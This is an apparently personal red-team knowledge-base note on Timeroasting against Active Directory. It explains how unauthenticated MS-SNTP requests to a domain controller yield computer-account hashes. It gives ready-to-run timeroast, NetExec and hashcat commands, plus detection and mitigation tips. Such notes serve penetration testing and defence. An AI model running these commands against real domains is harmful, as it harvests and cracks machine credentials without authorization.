---
note_id: AD-3-07
title: "Timeroasting"
type: technique
phase: cred
mitre: [T1110]
impact_tier: standard
state_modifying: false
tools: [timeroast, hashcat]
canvas_node_id: e3c93256c0c5
tags: [active-directory, technique, phase/cred, mitre/T1110]
---

# Timeroasting

**MITRE:** `T1110`  |  **Phase:** `cred`  |  **Tools:** `timeroast`, `hashcat`
> **Detection:** Anomalous NTP/MS-SNTP query volume against a DC.

---

### Affected object / attribute
**MS-SNTP authentication** — computer and trust accounts.

### Concept (deep)
MS-SNTP auth uses a checksum keyed by the **computer account password**. Unauthenticated crafted NTP requests to a DC yield `$sntp-ms$` hashes for **all computer accounts** (and sometimes gMSA) → crack with hashcat **31300**.

### Attack flow (Mermaid)
```mermaid
sequenceDiagram
    participant A as unauthenticated attacker
    participant DC
    A->>DC: Crafted MS-SNTP request (RID)
    DC-->>A: $sntp-ms$ hash
    A->>A: hashcat -m 31300
```

### Commands
```bash
# ── Extract hashes ──────────────────────────────────────────────────
sudo ./timeroast.py 10.0.10.5 | tee ntp.txt

# ── Or NetExec module ────────────────────────────────────────────────
nxc smb 10.0.10.5 -u '' -p '' -M timeroast

# ── Crack ────────────────────────────────────────────────────────────
hashcat -m 31300 ntp.txt rockyou.txt
```

### Detection
NTP requests from non-DC hosts with malformed/auth extensions; monitor **UDP 123**; rotate machine passwords (default 30 days helps).

---

## Connections
- **Parent MOC:** [[03 - Credential Access]]
- **Downstream / Next Steps:** [[M3 - Harvested Secrets]] *(machine hash)*
- **Related Concepts:** [[Kerberoasting]], [[AS-REP roasting]]
- **Tools Used:** [[Timeroast]], [[hashcat]]
- **Visual Map:** [[AD.canvas]]
